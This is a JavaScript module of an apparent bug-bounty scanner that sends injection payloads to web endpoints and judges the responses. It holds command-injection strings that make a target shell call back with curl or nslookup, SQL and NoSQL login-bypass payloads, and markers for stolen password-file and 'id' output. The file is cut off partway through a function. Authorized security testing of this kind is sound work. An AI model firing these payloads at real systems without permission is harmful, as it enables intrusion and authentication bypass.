'use strict';

/**
 * NEXUS-BOUNTY :: active payload probe
 * ---------------------------------------------------------------------------
 * The recon pipeline answers "what is exposed". This module answers a narrower,
 * noisier question: "does this parameter reflect, evaluate, execute or fetch
 * what I send it?" It is deliberately not a crawler and not a browser: it takes
 * endpoints the operator already has (a scan's endpoint list or explicit URLs),
 * injects one payload family at a time, and grades the response with a detector
 * that is specific to that family.
 *
 * Design rules:
 *   - GET/POST only, one request at a time, hard request budget, rate limit.
 *   - Every family has a detector, not a payload dump: a reflection only counts
 *     when the raw payload survives into the body; an SQLi needs an error string
 *     or a true/false differential; a redirect needs a cross-origin Location.
 *   - A WAF block page stops that family and is reported as blocked, never as a
 *     finding. A 200-status block page is not a clean response.
 *   - Findings are returned with the payload, status and a body snippet so a
 *     human can reproduce the request without reading this file.
 *
 * This is an MVP with honest limits: it does not solve JS challenges, does not
 * run a headless browser for DOM XSS, and cannot prove blind OOB families
 * (SSRF/JNDI/OOB XXE) without an external collaborator. Those are marked
 * `confidence: 'blind'` rather than reported as confirmed.
 */

const hunt = require('./hunt');
const familyScripts = require('./scripts/family-scripts');
const signals = require('./signals');
const oob = require('./oob');
const threatMap = require('./threat-map');

/* HTTP proxies need an undici dispatcher: Node's fetch does not read
   HTTP_PROXY on its own, and a scan that silently bypasses the proxy is the
   exact leak this option exists to prevent. */
let ProxyAgent = null;
try { ({ ProxyAgent } = require('undici')); } catch (_) { /* optional at load */ }

const FAMILIES = [
  'xss', 'sqli', 'ssrf', 'ssti', 'lfi', 'open_redirect', 'xxe', 'cmdi',
  'crlf', 'nosqli', 'jwt', 'graphql', 'proto', 'cloud_meta', 'bypass_403',
  'cors', 'host_header', 'deser', 'jndi',
];

const META = {
  xss:          { severity: 'High',     title: 'Reflected cross-site scripting' },
  sqli:         { severity: 'High',     title: 'SQL injection' },
  ssrf:         { severity: 'High',     title: 'Server-side request forgery' },
  ssti:         { severity: 'High',     title: 'Server-side template injection' },
  lfi:          { severity: 'High',     title: 'Local file inclusion' },
  open_redirect:{ severity: 'Med',      title: 'Open redirect' },
  xxe:          { severity: 'High',     title: 'XML external entity injection' },
  cmdi:         { severity: 'Critical', title: 'Command injection' },
  crlf:         { severity: 'Med',      title: 'CRLF / header injection' },
  nosqli:       { severity: 'High',     title: 'NoSQL injection / auth bypass' },
  jwt:          { severity: 'High',     title: 'JWT alg:none accepted' },
  graphql:      { severity: 'Low',      title: 'GraphQL introspection exposed' },
  proto:        { severity: 'High',     title: 'Prototype pollution' },
  cloud_meta:   { severity: 'High',     title: 'Cloud metadata (IMDS) exposure' },
  bypass_403:   { severity: 'High',     title: '403 bypass' },
  cors:         { severity: 'Med',      title: 'CORS origin reflection with credentials' },
  host_header:  { severity: 'Med',      title: 'Host header injection' },
  deser:        { severity: 'High',     title: 'Unsafe deserialization reachable' },
  jndi:         { severity: 'Critical', title: 'JNDI lookup injection (Log4Shell shape)' },
};

const SQL_ERROR = /SQLITE_ERROR|SQL syntax[^;]{0,80}|mysql_(?:query|fetch|num_rows)|mysqli?_|MariaDB|ORA-\d{4,}|PostgreSQL[^;]{0,60}|pg_query|unclosed quotation mark|Incorrect syntax near|ODBC SQL Server|SequelizeDatabaseError|SQLSTATE\[[A-Z0-9]+\]|SQL command not properly ended/i;
/* WAF / bot-management block signatures.
 *
 * `{"response":"block"}` is the one that mattered: DataDome, PerimeterX and
 * several CDN rulesets answer a JSON body with that shape and a 403. It was not
 * in this list, so a blocked request looked like a normal response and the
 * boolean SQLi detector read the block-vs-200 difference as "the database
 * evaluated my condition". That is the worst kind of false positive - it reports
 * a WAF doing its job as a SQL injection.
 *
 * A block page is also frequently a 200 with a short body, so detection cannot
 * rely on status alone. */
/* Shared with the script engine (lib/waf-block.js). It used to live here only,
   which is why every Script Library template was blind to a block page. */
const wafBlock = require('./waf-block');
const SQLI_ERRORS = ["'", '"', "')", "1'", "1)"];
const SQLI_PAIRS = [
  ['1 AND 1=1', '1 AND 1=2'],
  ["' AND '1'='1", "' AND '1'='2"],
];
const LFI_SIGNS = ['root:x:0:0', 'daemon:x:', '[extensions]', '[fonts]', 'lab-web-01', 'PATH=/usr/local/sbin', '; for 16-bit app support', 'DOCUMENT_ROOT='];
/* Command output, not lab strings. `uid=` alone is a user table; the labelled
   form with a shell name (`uid=0(root)`) is `id` output. Windows markers are the
   `ver`/`set` output a shell returns. */
const CMDI_SIGNS = [
  /uid=\d+\([A-Za-z0-9_.-]+\)\s+gid=\d+/, /gid=\d+\([A-Za-z0-9_.-]+\)\s+groups=/,
  /PATH=C:\Windows/i, /Microsoft Windows \[Version [0-9]/i,
  /Volume in drive [A-Z] has no label/i, /^total \d+\s*$/m,
];
const META_SIGNS = ['ami-id', 'instance-id', 'instanceId', 'AccessKeyId', 'project-id', 'lab-role', 'ASIA'];
const XSS_REFLECT = /<script|onerror\s*=|onload\s*=|javascript:/i;

function familyPayloads(family, limit = 5) {
  const rows = hunt.search({ family, limit: 200 });
  const seen = new Set();
  const out = [];
  for (const row of rows) {
    const payload = String(row.payload ?? '');
    if (!payload || seen.has(payload)) continue;
    seen.add(payload);
    out.push(payload);
    if (out.length >= limit) break;
  }
  return out;
}

function urlLike(value) {
  return /^(https?:\/\/|file:\/\/|gopher:\/\/|dict:\/\/|\/\/)/i.test(String(value || ''));
}

function looksJson(text) {
  try { JSON.parse(text); return true; } catch (_) { return false; }
}

function snippet(body, needle, radius = 90) {
  const text = String(body || '');
  const at = text.toLowerCase().indexOf(String(needle || '').toLowerCase());
  if (at < 0) return text.slice(0, Math.min(180, text.length)).replace(/\s+/g, ' ');
  return text.slice(Math.max(0, at - radius), Math.min(text.length, at + String(needle).length + radius)).replace(/\s+/g, ' ');
}

function headerValue(res, name) {
  const key = String(name).toLowerCase();
  for (const [k, v] of Object.entries(res.headers || {})) {
    if (k.toLowerCase() === key) return Array.isArray(v) ? v.join(', ') : String(v);
  }
  return '';
}

function isHtml(res) {
  return /text\/html/i.test(headerValue(res, 'content-type'));
}

function headerObject(headers = {}) {
  const out = {};
  for (const [k, v] of Object.entries(headers)) out[String(k).toLowerCase()] = String(v);
  return out;
}

function wafBlocked(res) {
  /* One definition, shared with the script engine. Status is deliberately not a
     signal: a 403 is the most common application answer in this subject matter. */
  return wafBlock.isBlocked(res);
}

const backoff = require('./backoff');

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function finding(family, target, point, payload, res, matched, confidence = 'confirmed', detail = {}, overrides = {}) {
  /* A detector may prove a class the family title does not describe: the
     cross-account read runs inside the graphql family and used to be filed as
     "GraphQL introspection exposed" (Low) with BOLA evidence. Overrides keep
     the row a family belongs to and the finding honest about what it is. */
  const meta = META[family] || {};
  return {
    family,
    severity: overrides.severity || meta.severity || 'High',
    title: overrides.title || meta.title || family,
    /* The exact request, not the seed URL: a finding whose endpoint says
       `?q=nexus` cannot be reproduced. `res.request.url` carries the payload
       that actually produced the evidence. */
    endpoint: (res && res.request && res.request.url) || target.url,
    param: point ? point.name : null,
    payload: typeof payload === 'string' ? payload.slice(0, 400) : JSON.stringify(payload).slice(0, 400),
    status: res.status,
    confidence,
    evidence: {
      matched,
      snippet: snippet(res.body, typeof payload === 'string' ? payload : matched),
      location: res.location || '',
      ...detail,
    },
  };
}

/* ------------------------------------------------------------------ * 
 * Request runner
 * ------------------------------------------------------------------ */

function normalizeFamilies(list) {
  if (!list || list === 'all') return FAMILIES.slice();
  const wanted = new Set(String(list).split(',').map((s) => s.trim().toLowerCase()).filter(Boolean));
  return FAMILIES.filter((f) => wanted.has(f));
}

function normalizeTargets(input) {
  const rows = Array.isArray(input) ? input : [];
  const out = [];
  for (const raw of rows) {
    const target = typeof raw === 'string' ? { url: raw } : { ...(raw || {}) };
    if (!target.url) continue;
    try {
      const url = new URL(target.url);
      target.url = url.toString();
    } catch (_) {
      continue;
    }
    target.method = String(target.method || 'GET').toUpperCase();
    if (target.method !== 'GET' && target.method !== 'POST') target.method = 'GET';
    target.headers = { ...(target.headers || {}) };
    if (target.contentType) target.headers['Content-Type'] = target.contentType;
    target.headers['User-Agent'] = target.headers['User-Agent']
      || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
    out.push(target);
  }
  /* POST targets first: nosqli/graphql/proto/deser/xxe only exist there, and a
     GET-only endpoint list would otherwise consume the budget before them. */
  const paramCount = (target) => {
    try { return [...new URL(target.url).searchParams.keys()].length; } catch (_) { return 0; }
  };
  return out.sort((a, b) =>
    (b.method === 'POST' ? 1 : 0) - (a.method === 'POST' ? 1 : 0) || paramCount(b) - paramCount(a));
}

function pointsFor(target) {
  const points = [];
  try {
    const u = new URL(target.url);
    for (const [name, value] of u.searchParams.entries()) {
      points.push({ location: 'query', name, value });
    }
  } catch (_) { /* validated already */ }

  if (target.method === 'POST' && target.body) {
    const ctype = String(headerObject(target.headers)['content-type'] || '').toLowerCase();
    if (ctype.includes('json')) {
      try {
        const obj = JSON.parse(target.body);
        for (const [name, value] of Object.entries(obj)) {
          if (typeof value !== 'object' || value === null) points.push({ location: 'json', name, value });
        }
      } catch (_) { /* invalid JSON body: no points */ }
    } else if (ctype.includes('x-www-form-urlencoded')) {
      for (const [name, value] of new URLSearchParams(target.body).entries()) {
        points.push({ location: 'body', name, value });
      }
    }
  }
  return points;
}

function buildRequest(target, point, payload, extra = {}) {
  let url = target.url;
  let body = extra.body !== undefined ? extra.body : target.body;
  let headers = { ...headerObject(target.headers), ...(extra.headers || {}) };

  if (point && payload !== null && payload !== undefined) {
    if (point.location === 'query') {
      const u = new URL(url);
      if (point.raw) {
        const pairs = [...u.searchParams.entries()].map(([k, v]) =>
          `${encodeURIComponent(k)}=${k === point.name ? String(payload) : encodeURIComponent(v)}`);
        u.search = pairs.length ? `?${pairs.join('&')}` : '';
      } else {
        u.searchParams.set(point.name, String(payload));
      }
      url = u.toString();
    } else if (point.location === 'body') {
      const params = new URLSearchParams(body || '');
      params.set(point.name, String(payload));
      body = params.toString();
    } else if (point.location === 'json') {
      let obj;
      try { obj = JSON.parse(body || '{}'); } catch (_) { obj = {}; }
      obj[point.name] = payload;
      body = JSON.stringify(obj);
    }
  }

  return {
    url,
    method: extra.method || target.method || 'GET',
    headers,
    body: extra.method === 'GET' ? undefined : body,
  };
}

async function send(ctx, target, point, payload, extra = {}) {
  if (ctx.shouldStop && ctx.shouldStop()) {
    const err = new Error('stopped');
    err.code = 'STOPPED';
    throw err;
  }
  if (ctx.budget.used >= ctx.budget.max) {
    const err = new Error('request budget exhausted');
    err.code = 'BUDGET';
    throw err;
  }
  if (ctx.script && ctx.script._quota && ctx.script.requests >= ctx.script._quota) {
    const err = new Error('family budget exhausted');
    err.code = 'FAMILY_BUDGET';
    throw err;
  }
  const wirePayload = typeof ctx.transform === 'function' && payload !== null && payload !== undefined
      ? ctx.transform(String(payload))
      : payload;
    const request = buildRequest(target, point, wirePayload, extra);
    /* A role replaces the credential headers and nothing else: identity is not
       a request shape. `anon` strips both so a family can ask what a visitor
       with no session sees. */
    if (extra.role && typeof ctx.roleHeaders === 'function') {
      try {
        const roleHeaders = ctx.roleHeaders(extra.role);
        for (const name of Object.keys(request.headers)) {
          if (/^(cookie|authorization)$/i.test(name)) delete request.headers[name];
        }
        Object.assign(request.headers, roleHeaders);
      } catch (err) {
        /* An unknown role is an operator error, not a target signal: fail the
           family loudly instead of quietly testing the base session. */
        const roleErr = new Error(err.message);
        roleErr.code = 'UNKNOWN_ROLE';
        throw roleErr;
      }
    }
    ctx.budget.used += 1;
    ctx.requests += 1;
    if (ctx.script) ctx.script.requests += 1;
    if (ctx.rateLimit > 0) await sleep(Math.max(0, 1000 / ctx.rateLimit));

    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), ctx.timeoutMs);
    const started = Date.now();
    try {
      /* One paced retry on 429/503. The body is not read until the retry
         decision is made, so a throttled attempt never becomes a finding. */
      let res;
      for (let attempt = 0; ; attempt += 1) {
        res = await fetch(request.url, {
          method: request.method,
          headers: request.headers,
          body: request.body,
          redirect: 'manual',
          signal: controller.signal,
          ...(ctx.dispatcher ? { dispatcher: ctx.dispatcher } : {}),
        });
        if (!backoff.isRetryable(res.status) || attempt >= 1) break;
        const wait = backoff.retryAfterMs(res.headers, 8000);
        ctx.throttled = (ctx.throttled || 0) + 1;
        ctx.budget.used += 1;
        ctx.requests += 1;
        if (ctx.script) ctx.script.requests += 1;
        if (typeof ctx.onThrottle === 'function') ctx.onThrottle(wait);
        await sleep(wait);
      }
      const text = await res.text();
      const out = {
        status: res.status,
        headers: Object.fromEntries(res.headers.entries()),
        body: text.slice(0, 2 * 1024 * 1024),
        location: res.headers.get('location') || '',
        timeMs: Date.now() - started,
        request,
      };
      if (wafBlocked(out)) ctx.blockedSeen = true;
      /* The attempt record needs the shape of the request, not just its verdict:
         the content type the application actually served, how long it took, and
         which identity asked. Without these a reviewer cannot tell a JSON API
         from an HTML error page with the same status code. */
      if (ctx.script) {
        if (!ctx.script._contentType) {
          ctx.script._contentType = String(out.headers['content-type'] || '').split(';')[0].trim();
        }
        ctx.script._timingMs = (ctx.script._timingMs || 0) + (Number(out.timeMs) || 0);
        if (extra.role) ctx.script._identity = String(extra.role).slice(0, 40);
      }
      return out;
    } catch (err) {
      /* undici wraps connector failures in TypeError('fetch failed') and puts the
         real reason (proxy refused, TLS, DNS) in .cause. Without it a dead
         SOCKS exit reads as a bare "fetch failed", which is useless in a scan
         log. */
      const cause = err.cause ? String(err.cause.message || err.cause) : '';
      const message = err.name === 'AbortError' ? 'timeout' : (cause ? `${err.message}: ${cause}` : err.message);
      return { error: message, timeMs: Date.now() - started, request };
    } finally {
      clearTimeout(timer);
    }
  }

/* ------------------------------------------------------------------ * 
 * Family probes
 * ------------------------------------------------------------------ */

async function probeXss(ctx, target, baseline) {
  const points = pointsFor(target).filter((p) => p.location !== 'json' || target.method === 'POST');
  if (!points.length) return null;
  const payloads = familyPayloads('xss', Math.max(3, ctx.perFamily));
  for (const point of points.slice(0, 4)) {
    for (const payload of payloads) {
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) {
        ctx.log(`xss · blocked by a WAF page at ${point.name}`);
        return null;
      }
      if (!isHtml(res)) continue;
      if (!res.body.includes(payload)) continue;
      if (!XSS_REFLECT.test(payload)) continue;
      /* A raw substring hit is not execution. The payload can land inside a
         textarea, a comment, a JSON blob or an attribute it cannot break out of
         and never run - the same reject the writeups corpus names for this
         class. Parse the position before calling it reflected XSS. */
      const at = res.body.indexOf(payload);
      const inert = require('./scripts/util').inertContext(res.body, at, payload);
      if (inert) { ctx.log(`xss · payload reflected but inert (${inert})`); continue; }
      return finding('xss', target, point, payload, res, 'payload sits in an executable position in the parsed markup');
    }
  }
  return null;
}

async function probeSqli(ctx, target, baseline) {
  const points = pointsFor(target);
  if (!points.length) return null;
  for (const point of points.slice(0, 3)) {
    for (const payload of SQLI_ERRORS) {
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      if (SQL_ERROR.test(res.body)) {
        return finding('sqli', target, point, payload, res, 'SQL error string in response');
      }
    }
    for (const [truthy, falsy] of SQLI_PAIRS) {
      /* Two repeats per side, plus a benign control. One pair cannot tell a SQL
         condition from a page that pads itself (ads, nonce, timestamp, A/B
         bucket): the repeats have to agree before the pair is allowed to mean
         anything. */
      const t1 = await send(ctx, target, point, truthy);
      const f1 = await send(ctx, target, point, falsy);
      const t2 = await send(ctx, target, point, truthy);
      const f2 = await send(ctx, target, point, falsy);
      if ([t1, f1, t2, f2].some((res) => res.error)) continue;
      /* A block on EITHER half of the pair destroys the comparison: the two
         requests are no longer the same request with a different condition, so
         any difference between them is the WAF's, not the database's. This is
         checked before anything else because it is the failure that produced a
         SQLi finding on a site whose firewall was working correctly. */
      if ([t1, f1, t2, f2].some((res) => wafBlocked(res))) {
        ctx.log(`sqli · ${point.name} · WAF blocked one half of the boolean pair; comparison abandoned`);
        return null;
      }
      const lenOf = (res) => (res.body || '').length;
      const agree = (a, b) => a.status === b.status
        && Math.abs(lenOf(a) - lenOf(b)) <= Math.max(8, 0.02 * Math.max(lenOf(a), lenOf(b)));
      if (!agree(t1, t2) || !agree(f1, f2)) {
        ctx.log(`sqli · ${point.name} · repeats disagree (${lenOf(t1)}/${lenOf(t2)} true, ${lenOf(f1)}/${lenOf(f2)} false) - page varies on its own`);
        continue;
      }
      const trueLen = (lenOf(t1) + lenOf(t2)) / 2;
      const falseLen = (lenOf(f1) + lenOf(f2)) / 2;
      const delta = Math.abs(trueLen - falseLen);
      const baseLen = Math.max(1, trueLen, falseLen);
      const statusDiffers = t1.status !== f1.status;
      const bothOk = t1.status >= 200 && t1.status < 300 && f1.status >= 200 && f1.status < 300;
      /* A status difference alone is NOT a boolean SQLi. It is equally
         consistent with a rate limit, a redirect, a cache, or a WAF that only
         matched one payload - so it is reported as a lead with the reason, never
         as a confirmed injection. A real boolean needs the bodies to differ
         while both responses are otherwise valid. */
      if (statusDiffers) {
        if (!bothOk || t1.status >= 500 || f1.status >= 500) {
          ctx.log(`sqli · ${point.name} · status ${t1.status}/${f1.status} differs but one side is not a 2xx; not a boolean differential`);
          continue;
        }
        return finding('sqli', target, point, `${truthy} / ${falsy}`, t1,
          `boolean differential: status ${t1.status} vs ${f1.status}, stable over 2 repeats`, 'likely',
          { repeats: 2, stable: true, trueStatus: t1.status, falseStatus: f1.status });
      }
      if (!(delta / baseLen > 0.18 && delta > 20)) continue;
      /* Control: a benign value of the same shape. If it lands as close to the
         "true" body as the true payload does, the delta is not a SQL condition
         - it is whatever makes this page vary. */
      const controlValue = `nx${Math.random().toString(36).slice(2, 8)}`;
      const control = await send(ctx, target, point, controlValue);
      if (control.error) continue;
      if (Math.abs(lenOf(control) - trueLen) <= Math.max(20, delta * 0.5)) {
        ctx.log(`sqli · ${point.name} · control (${lenOf(control)}B) sits as close to the true side as the payload does; not a SQL condition`);
        continue;
      }
      return finding('sqli', target, point, `${truthy} / ${falsy}`, t1,
        `stable boolean differential: ${Math.round(delta)}B between true and false over 2 repeats (control ${lenOf(control)}B)`,
        'likely',
        { repeats: 2, stable: true, trueLen, falseLen, control: controlValue, controlLen: lenOf(control), falseSnippet: snippet(f1.body, '') });
    }
  }
  return null;
}

async function probeLfi(ctx, target, baseline) {
  const points = pointsFor(target);
  if (!points.length) return null;
  const payloads = familyPayloads('lfi', Math.max(4, ctx.perFamily));
  for (const point of points.slice(0, 3)) {
    for (const payload of payloads) {
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      /* A file marker already in the baseline is page furniture (a docs page
         that shows /etc/passwd, a user table, a config sample), not a read. */
      const hit = signals.firstNewSign(baseline, res.body, LFI_SIGNS);
      if (hit) return finding('lfi', target, point, payload, res, `file marker: ${hit}`);
    }
  }
  return null;
}

async function probeCmdi(ctx, target, baseline) {
  const points = pointsFor(target);
  if (!points.length) return null;

  /* ---- out-of-band: a shell that fetches our host proves execution even when
     the command's output is discarded (the common case in a web app). ---- */
  if (oob.address()) {
    /* Control first: the callback URL sent as a plain value. If that fires, the
       endpoint fetches arbitrary values (link preview, image proxy, a parser
       that resolves text) and a command callback proves nothing specific. */
    let controlClean = null;
    if (points[0]) {
      const ctl = oob.mint(`cmdi:control:${target.url}`);
      const ctlRes = await send(ctx, target, points[0], ctl.url);
      const ctlHit = (!ctlRes.error && !wafBlocked(ctlRes))
        ? await oob.awaitInteraction(ctl.token, Math.min(1500, ctx.oobWaitMs))
        : null;
      controlClean = !ctlHit;
      if (ctlHit) ctx.log('cmdi · control callback fired without a command — callbacks on this endpoint are not specific');
    }
    const builders = [
      (cb) => `; curl -s ${cb.url} ;`,
      (cb) => `| curl -s ${cb.url} |`,
      (cb) => `; nslookup ${cb.host} ;`,
      (cb) => `$(curl -s ${cb.url})`,
    ];
    for (const point of points.slice(0, 2)) {
      for (const build of builders) {
        /* One token per attempt: a shared token lets a late hit from the
           previous request be credited to the one currently waiting. */
        const cb = oob.mint(`cmdi:${point.name}:${target.url}`);
        if (!cb) continue;
        const payload = build(cb);
        const res = await send(ctx, target, point, payload);
        if (res.error || wafBlocked(res)) continue;
        const hit = await oob.awaitInteraction(cb.token, ctx.oobWaitMs);
        if (hit) {
          const weak = controlClean === false;
          return finding('cmdi', target, point, payload, res,
            `out-of-band interaction from ${hit.remote || 'the target'} — a shell executed a command that called back${weak ? ' (control also fired: the channel is not command-specific)' : ''}`,
            weak ? 'likely' : 'confirmed',
            { oob: { token: cb.token, kind: hit.kind, path: hit.path, remote: hit.remote, at: hit.at, controlClean }, oobProven: !weak });
        }
      }
    }
  }

  const payloads = familyPayloads('cmdi', Math.max(4, ctx.perFamily));
  const baselineMs = baseline && !baseline.error ? Number(baseline.timeMs) || 0 : 0;
  for (const point of points.slice(0, 3)) {
    for (const payload of payloads) {
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      /* uid=/gid= appear on any page that prints a user list; only a marker
         absent from the baseline is command output. */
      const hit = signals.firstNewSign(baseline, res.body, CMDI_SIGNS);
      if (hit) return finding('cmdi', target, point, payload, res, `command output: ${String(hit)}`);
      /* `;sleep 5;` prints nothing but delays the response. A five-second
         delay over a sub-second baseline is a command-execution signal, not a
         slow page. */
      if (/sleep\s+\d/i.test(payload) && res.timeMs > 4000 && res.timeMs > baselineMs + 3000) {
        return finding('cmdi', target, point, payload, res, `command delay: ${res.timeMs}ms (baseline ${baselineMs}ms)`, 'likely');
      }
    }
  }
  return null;
}

/* SSTI deliberately has no out-of-band path. The common engines (Jinja2,
   Twig, Freemarker, Velocity) do not expose an arbitrary URL fetch from a
   template expression without a gadget chain, and a payload that only *might*
   reach one is not a detector. The arithmetic evaluation below is the honest
   proof for this class: 1337*7 has to be computed by the engine. */
async function probeSsti(ctx, target, baseline) {
  const points = pointsFor(target);
  if (!points.length) return null;

  const payloads = ['{{1337*7}}', '${1337*7}', '#{1337*7}', '<%= 1337*7 %>', '{1337*7}'];
  for (const point of points.slice(0, 3)) {
    for (const payload of payloads) {
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      /* 9359 is a plausible number on a pricing or stats page. Only a 9359 that
         the baseline did not contain is an evaluation. */
      if (res.body.includes('9359') && !signals.inBaseline(baseline, '9359')) {
        return finding('ssti', target, point, payload, res, 'template expression evaluated to 9359');
      }
    }
  }
  return null;
}

async function probeOpenRedirect(ctx, target, baseline) {
  const points = pointsFor(target);
  if (!points.length) return null;
  const payloads = familyPayloads('open_redirect', Math.max(3, ctx.perFamily));
  const targetHost = (() => { try { return new URL(target.url).hostname; } catch (_) { return ''; } })();
  /* The host our payload actually names. "Location leaves the target host" is not
     the property: wolt.com/search answered 301 -> /en/search and was reported as an
     open redirect, because any off-host bounce looked like one. What matters is
     that the destination is the host WE put in the request - and a payload with no
     parsable host (a bare path) cannot prove that, so it is not reported. */
  const payloadHost = (value) => {
    const raw = String(value || '').trim();
    const candidates = [raw, raw.startsWith('//') ? `https:${raw}` : '', `https://${raw.replace(/^\/+/, '')}`];
    for (const candidate of candidates) {
      try {
        const parsed = new URL(candidate);
        if (parsed.hostname) return parsed.hostname.toLowerCase();
      } catch (_) { /* not a host-bearing value */ }
    }
    return '';
  };
  for (const point of points.slice(0, 3)) {
    for (const payload of payloads) {
      const anchor = payloadHost(payload);
      if (!anchor) continue;
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      let loc = res.location || '';
      if (!loc) {
        const meta = /http-equiv=["']refresh["'][^>]*url=([^"'> ]+)/i.exec(res.body || '');
        if (meta) loc = meta[1];
      }
      if (!loc) continue;
      let host = '';
      try { host = new URL(loc, target.url).hostname.toLowerCase(); } catch (_) {}
      if (host === anchor || host.endsWith(`.${anchor}`)) {
        return finding('open_redirect', target, point, payload, res, `Location left ${targetHost} for ${host}, the host the payload named`, 'confirmed', { location: loc, payloadHost: anchor });
      }
      if (host && host !== targetHost) {
        ctx.log(`open_redirect · ${host} is off-host but is not the payload host (${anchor}); a site-wide bounce is not an open redirect`);
      }
    }
  }
  return null;
}

async function probeCrlf(ctx, target, baseline) {
  const points = pointsFor(target);
  if (!points.length) return null;
  const payloads = familyPayloads('crlf', Math.max(3, ctx.perFamily));
  for (const point of points.slice(0, 2)) {
    for (const payload of payloads) {
      const res = await send(ctx, target, { ...point, raw: true }, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      const headerNames = Object.keys(res.headers || {}).map((h) => h.toLowerCase());
      const injectedHeader = headerNames.find((h) => h.startsWith('x-injected') || h.startsWith('x-nexus-probe'));
      if (injectedHeader) {
        return finding('crlf', target, point, payload, res, `injected header ${injectedHeader}`);
      }
      const rawHex = headerValue(res, 'x-raw-location');
      if (rawHex) {
        try {
          const decoded = Buffer.from(rawHex, 'hex').toString('utf8');
          if (/x-injected|x-nexus-probe|set-cookie/i.test(decoded)) {
            return finding('crlf', target, point, payload, res, 'CRLF reached the response header', 'likely', { decoded: decoded.slice(0, 200) });
          }
        } catch (_) {}
      }
    }
  }
  return null;
}

async function probeNosqli(ctx, target, baseline) {
  if (target.method !== 'POST' || !target.body) return null;
  const ctype = String(headerObject(target.headers)['content-type'] || '').toLowerCase();
  const points = pointsFor(target);
  if (!points.length) return null;

  const attempts = [];
  if (ctype.includes('json')) {
    attempts.push({
      label: 'JSON $ne operator',
      body: JSON.stringify(Object.fromEntries(points.map((p) => [p.name, { $ne: null }]))),
      headers: { 'Content-Type': 'application/json' },
    });
    attempts.push({
      label: 'JSON $gt operator',
      body: JSON.stringify(Object.fromEntries(points.map((p) => [p.name, { $gt: '' }]))),
      headers: { 'Content-Type': 'application/json' },
    });
    attempts.push({
      label: 'JSON $where tautology',
      body: JSON.stringify(Object.fromEntries(points.map((p, i) => [p.name, i === 0 ? { $where: 'return true' } : { $ne: null }]))),
      headers: { 'Content-Type': 'application/json' },
    });
  } else if (ctype.includes('x-www-form-urlencoded')) {
    const params = new URLSearchParams();
    for (const p of points) params.set(`${p.name}[$ne]`, 'x');
    attempts.push({ label: 'form $ne operator', body: params.toString(), headers: { 'Content-Type': 'application/x-www-form-urlencoded' } });
  }

  for (const attempt of attempts) {
    const res = await send(ctx, target, null, null, {
      headers: attempt.headers,
      method: 'POST',
      body: attempt.body,
    });
    if (res.error) continue;
    if (wafBlocked(res)) return null;
    const baselineOk = baseline && baseline.status >= 200 && baseline.status < 300;
    if (!baselineOk && res.status >= 200 && res.status < 300 && /"ok"\s*:\s*true|token|logged in|welcome/i.test(res.body)) {
      return finding('nosqli', target, { name: '(body)' }, attempt.body, res, `${attempt.label} bypassed authentication`);
    }
  }
  return null;
}

async function probeGraphql(ctx, target) {
  const path = (() => { try { return new URL(target.url).pathname; } catch (_) { return ''; } })();
  const ctype = String(headerObject(target.headers)['content-type'] || '').toLowerCase();
  const roleCount = (ctx.roles || []).filter((name) => !/^(anon|anonymous|none|guest)$/i.test(name)).length;
  /* An object endpoint with a numeric id and two identities in hand is a BOLA
     candidate whatever its content type: access control lives on /api/x/1, not
     only behind /graphql. */
  const idBearing = /\/\d{1,10}(?=[/?#]|$)/.test(target.url);
  const looksGraphql = /graphql/i.test(path) || ctype.includes('json') || (idBearing && roleCount >= 2);
  if (!looksGraphql) return null;

  /* Access control first. A two-identity read proves BOLA whether or not
     introspection is enabled, and it works on any verb, so it must not sit
     behind the POST+introspection preconditions. */
  const crossAccount = await probeCrossAccount(ctx, target, 'graphql');
  if (crossAccount) return crossAccount;

  if (target.method !== 'POST') return null;
  const queries = [
    '{"query":"{__schema{types{name fields{name type{name}}}}}"}',
    '{"query":"query{__typename}"}',
  ];
  for (const query of queries) {
    const res = await send(ctx, target, null, null, {
      headers: { 'Content-Type': 'application/json' },
      method: 'POST',
      body: query,
    });
    if (res.error) continue;
    if (wafBlocked(res)) return null;
    let parsed = null;
    try { parsed = JSON.parse(res.body); } catch (_) {}
    const data = parsed && parsed.data;
    if (data && (data.__schema || data.__typename !== undefined || data.ok !== undefined)) {
      return finding('graphql', target, { name: '(body)' }, query, res, 'GraphQL response returned for an introspection query');
    }
  }
  /* Introspection is off. Two identities are the only remaining way to prove
     access control on this endpoint: the same node id, asked for by the
     account that owns it and by an account that does not. */
  return probeCrossAccount(ctx, target, 'graphql');
}

/**
 * Cross-account object access (BOLA) for the scan stage.
 *
 * Only runs when the operator supplied at least two named identities, because
 * a single session cannot prove anything: "the body differs" is also what an
 * error page looks like. The proof here is that the attacker's response
 * carries values that appear in the victim's object and nowhere in the
 * attacker's own object, with a ghost id as the catch-all control.
 */
async function probeCrossAccount(ctx, target, family = 'idor') {
  const names = (ctx.roles || []).filter((name) => !/^(anon|anonymous|none|guest)$/i.test(name));
  if (names.length < 2) return null;
  if (typeof ctx.roleHeaders !== 'function') return null;

  const [victim, attacker] = names;
  const ids = [];
  try {
    const u = new URL(target.url);
    for (const [, value] of u.searchParams.entries()) {
      if (/^\d{1,10}$/.test(String(value))) ids.push({ location: 'query', value: String(value) });
    }
    const segments = u.pathname.split('/');
    for (const seg of segments) {
      if (/^\d{1,10}$/.test(seg)) ids.push({ location: 'path', value: seg });
    }
  } catch (_) { /* unparsable URL: no id to vary */ }
  if (!ids.length) return null;
  const objectId = ids[0].value;

  const readAs = async (role, id) => {
    const url = target.url.replace(new RegExp(`/${objectId}(?=/|\\?|$)`), `/${id}`);
    const res = await send(ctx, { ...target, url }, null, null, { role });
    return res;
  };

  const victimRes = await readAs(victim, objectId);
  if (victimRes.error || wafBlocked(victimRes)) return null;
  const attackerRes = await readAs(attacker, objectId);
